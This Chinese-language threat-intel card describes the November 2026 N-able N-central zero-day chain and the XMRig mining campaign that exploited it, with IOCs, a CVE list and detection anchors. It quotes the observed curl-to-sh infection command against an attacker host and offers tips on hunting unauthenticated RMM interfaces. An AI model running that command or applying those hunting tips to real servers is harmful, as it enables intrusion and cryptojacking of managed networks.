# N-able N-central RMM 4EverAble2Shell 零日集群与矿机在野利用（2026-11）

- 标签: rmm-management-plane, nable-n-central, 4everable2shell, agent2shell, apache-axis-soap-gadget, unauth-rce-chain, xmrig-miner-ioc, msp-supply-chain
- 概括: 独立研究员 Sean Bales（MSPNightmare）11 月连发 N-able N-central 三组零日（Able2Shell→4EverAble2Shell/Agent2Shell，共 24 CVE）；4EverAble2Shell 链=捆绑的 EOL Apache Axis 组件 CVE-2026-90436（SOAP fault 处理不安全类实例化→JLine gadget→nable 账户 RCE）叠加 N-central 提权→root；N-able 官方确认攻击者经未关闭的 Legacy API 入场，XMRig 矿机已感染 21 台 N-central 服务器（**19 台已打 Hotfix 2——补丁不充分实证**），11-16 HF3 一次性修 17 个 CVE（CVE-2026-129271~129287）并永久移除 Legacy API，11-20 HF4 再修 Java4Shell（CVE-2026-114938，CISA 催打）
- 类型: intel（真实事件攻击链+24 CVE 零日集群+官方 IOC 基线）
- 日期: 2026-11-09（零日开始）~ 2026-11-20（HF4）；2026-12-02 收录

## 完整打法

（<gap-id> / <card-id>；判定 ADOPT 限定增量，知识资产层）

一手源（r.jina.ai 中转抓取实测 200，快照在本卡 workspace evidence/）：
- N-able 官方 HF3 发行说明 `status.n-able.com/2026/11/16/n-central-2026-4-hf3-release-notes/`
  （nable_hf3_release_notes.txt，build 2026.4.1.39，2026-11-16 21:04 UTC）
- THN 11-13 利用专题 `thehackernews.com/2026/11/hackers-exploit-n-central-flaws-to.html`
  （thn_20261113_exploitation_21servers.txt，21 台受害+官方 IoC 全集）
- THN 11-17 补丁综述 `thehackernews.com/2026/11/n-able-patches-17-n-central-flaws-as.html`
  （thn_20261117_17cve_patch_excerpt.md，17 CVE 清单逐字摘录）
- MSPNightmare 24 CVE 仓库 `github.com/MSPNightmare/CVEs/tree/main/0-Days/N-Central N-Able`
  （mspnightmare_24cves_repo.txt，commit 9891d21 2026-11-16）
- 二手转述 FreeBuf 512937（2026-11-18 前后，本卡 gap 登记触发源）

### 事件时间线（五源拼合）

1. **11-02** HF1（修 CVE-2026-98432/111497/114406），改 Agent↔Probe 通信方式
2. **11-09** N-able 开始响应**非负责任披露的零日**（官方博客自述 "Since November 9"）
3. **11-10** HF2 发布；Able2Shell（第一组）暴露；托管环境一度整体下线自保
4. **11-12** MSPNightmare GitHub 公布 4EverAble2Shell/Agent2Shell 目录（先技术细节后 CVE 编号）
5. **11-13** 在野利用确认：21 台服务器中招（19 台已打 HF2）；N-able 限制托管环境功能（Legacy API 默认关、Intune 集成关），敦促 on-prem 自查关闭 Legacy API
6. **11-16** HF3（build 2026.4.1.39）发布：**一次性修 17 个 CVE**，Legacy API 配置项彻底移除（永久封堵）；MSPNightmare 同日公布全部 24 CVE
7. **11-20** HF4：修 CVE-2026-114938（Java4Shell，Java 关键 RCE，CISA 催打），恢复 RDP 远控与 Intune

### 4EverAble2Shell 攻击链（Previdian VULN-2026-0009 口径 + Huntback 实证）

1. **入口**：未关闭的 **Legacy API**（HF3 前产品内可开）→ 暴露在公网/可达面的 N-central 服务器
2. **RCE 原语**：捆绑的 **Apache Axis** 组件 CVE-2026-90436（CVSS 9.8）——
   "unsafe class instantiation during SOAP fault processing"：构造 SOAP 请求使
   **攻击者选定的 JLine 类**处理恶意输入 → 以 `nable` 服务账户执行命令
   （Java gadget 链形态：Axis SOAP fault 处理器 + JLine 类实例化，非经典
   readObject 反序列化——审计闭源 Java 产品时注意此类"工厂/反射实例化"型 sink）
3. **提权**：叠加 N-central 本地提权弱点 → **root**（Windows 侧为 SYSTEM）
4. **载荷**：下载执行 shell 脚本 `jup.sh`（回传诊断信息+命令输出）→ XMRig 门罗币矿机
5. **Agent2Shell 侧**（并行披露组）：攻击 Agent/Probe 通信与设备仿冒——
   HF1 后未同步升级 Agent+Probe 的环境可被仿冒（HF3 加设备识别：SMBIOS ID
   或 machine ID 双缺即拒连）

### 矿机在野利用与 IOC 全集（N-able 官方 11-13 确认，逐字符锚定）

感染命令行（Huntback 观测）：
```
mount -o remount,exec /tmp 2>/dev/null; curl -fsSL hxxp://157.20.241[.]16:8080/jup.sh | sh -s nc_[target-IP-redacted]
```

矿机行为：**只用一半可用 CPU 核**（降观测度）；受害服务器分布美/南非/加/英/德/法/瑞典。

官方 IoC（5 URL + 3 出站）：
- `157.20.241[.]16:8080/jup.sh` / `:8080/xvgz` / `:8080/xmrig.tgz`
- `157.20.241[.]16:8080/ob/cronhit?h=jup_start_<rig>&persist=<method>`（持久化回调端点）
- `157.20.241[.]16:8080/ob/fcheck`
- 出站：`157.20.241[.]16`（端口 8080、**19202-19418 连续段**）、
  `139.99.69[.]109:10128`、`79.76.51[.]56:39100`

Huntback 定性原话："The miner is the only payload we have seen, but the
escalation hands the operator root on a host that manages your customers'
endpoints. **Treat a hit as a full compromise, not a cleanup job.** Applying
Hotfix 2 is not enough on its own: **19 of the victims here were already
running it.**"

### HF3 17 CVE 清单（2026-11-16，官方口径）

- CVE-2026-129271 — N-central Patch Management 本地提权
- CVE-2026-129272 — MMS3 设备认证绕过（**可预测口令码**）
- CVE-2026-129273 — Audit Export syslog 注入 → **root 命令执行**
- CVE-2026-129274 — ServerMMS2 任务结果提交缺认证
- CVE-2026-129275 — repositoryItemGet 缺认证泄露策略
- CVE-2026-129276 — ServerMMS2 资产数据提交缺认证
- CVE-2026-129277 — ServerMMS 维护动作读取缺认证
- CVE-2026-129278 — Take Control 审计日志未认证篡改
- CVE-2026-129279 — 密码重置响应差异 → 用户枚举
- CVE-2026-129280 — ServerUI SOAP 操作缺授权检查
- CVE-2026-129281 — 只读用户可设 DeviceExecute 配置
- CVE-2026-129282 — 测试邮件 sendmail 参数注入（缺授权）
- CVE-2026-129283 — 自定义服务导入 XXE
- CVE-2026-129284 — Report Manager/Data Export 设置 SSRF
- CVE-2026-129285 — XMPP 动作响应源校验错误
- CVE-2026-129286 — SIS GenericFiles 版本路径穿越 → RCE
- CVE-2026-129287 — SIS 仓库解析器 XXE

MSPNightmare 24 CVE = 上述 17 + CVE-2026-125878~125883（HF2 前期 6 个）+ CVE-2026-91000。
研究员声明 "these are patched vulnerabilities and should not work on the
latest patch"——但**旧热修（HF2）确实被打穿**（19/21 受害者实证）。

### 检测/响应锚点（hack-team 增量视角）

1. **RMM/MSP 管理面 = 终端域 force multiplier**：一台 N-central 服务器管着客户
   全部托管终端，root 落地即等同横向全权。暴露面盘点须把 MSP 管理平面
   （N-central/ConnectWise/Kaseya/Datto/ScreenConnect 等）单列一类；
   MSPNightmare 仓库同期还有 **ConnectWise 0-Days 目录**——MSP 产品族逐厂
   审计是活跃狩猎场，目标选型时可复用该研究员披露节奏做窗口判断。
2. **EOL 组件捆绑 gadget 面**：Apache Axis 1.x（EOL 多年）作为闭源商业产品的
   捆绑组件存活，sink 形态是 SOAP fault 处理里的"不安全类实例化"（JLine），
   非经典 readObject。审计闭源 Java 产品先解包盘点捆绑 jar（axis/jline 等），
   再沿"处理器→工厂/反射实例化"路径找 gadget。
3. **未授权组件指纹**：17 CVE 里 6+ 个 missing authentication 集中在
   ServerMMS2/MMS3/SIS/Take Control/DeviceExecute 等 RMM 专有组件——
   遇到 N-central 面时这些组件名+操作名（repositoryItemGet/asset data
   submission/maintenance action）即接口指纹，先测未授权再谈参数。
4. **矿机检测三锚**（服务器侧）：CPU 用量 ≈ 核数一半的稳态异常 ×
   `/tmp` remount exec 事件 × 出站目的端口落在 19202-19418 连续段
   （或 cronhit/fcheck 路径特征）。
5. **补丁充分性实证链**：HF2 明确修过 Able2Shell 面但 4EverAble2Shell 仍打穿
   已打补丁的 19 台——与 KB ai-patch-attack-map-variant-gap 呼应，
   patch-diff-exploit S4b「补丁充分性三判据」的又一现实依据；
   对 MSP 类目标，"厂商已发补丁"≠"该主机已免疫"，热修谱系（HF1→HF4）须逐条核对。
6. **响应定性**：矿机是观测到的唯一载荷，但提权交付的是管理面 root——
   按 Huntback 口径按全失陷处置（换凭证/重建，非清理矿机了事）。

### 与 hack-team 既有能力对照（判定依据）

| 事件要素 | 既有承载 | 缺口 |
|---|---|---|
| Java 反序列化/XXE gadget | deserialization-xxe（Java/PHP/Python/.NET 专项） | 无 Axis SOAP fault 不安全类实例化场景与 RMM 产品族对象 |
| 未授权路径猎杀 | unauth-path-key-hunt | 通用 Web 面向，无 RMM 专有组件接口指纹（ServerMMS2/SIS/Take Control） |
| 管理面暴露集群先例 | KB pan-os-mgmt-rce-cluster-2026q4（PAN-OS） | 网络设备管理面；无 MSP RMM 管理面（终端域级联） |
| 补丁不充分实证 | KB ai-patch-attack-map-variant-gap + patch-diff-exploit S4b | 增补第三例（HF2 已打仍被 4EverAble2Shell 打穿） |
| 矿机 IoC 检测 | adcs-detection-baseline（Windows 域内） | 无服务器侧 XMRig 半核节流+/tmp exec/连续端口段检测锚 |
| N-able/N-central/RMM/MSP 供应链向量 | **全库零覆盖（本条目补齐，grep 坐实 0 命中）** | — |

### 证据要求

复跑者应留：四件快照（本 workspace evidence/ 下 nable_hf3_release_notes.txt /
thn_20261113_exploitation_21servers.txt / thn_20261117_17cve_patch_excerpt.md /
mspnightmare_24cves_repo.txt）；IOC 引用须与官方公告逐字符一致（IP/端口段/
路径不得改写）；"21 台服务器"表述必须带 "19 台已打 Hotfix 2" 限定；
CVE 清单以 THN 11-17 摘录与 MSPNightmare 仓库目录双源核对（17+6+1=24）。
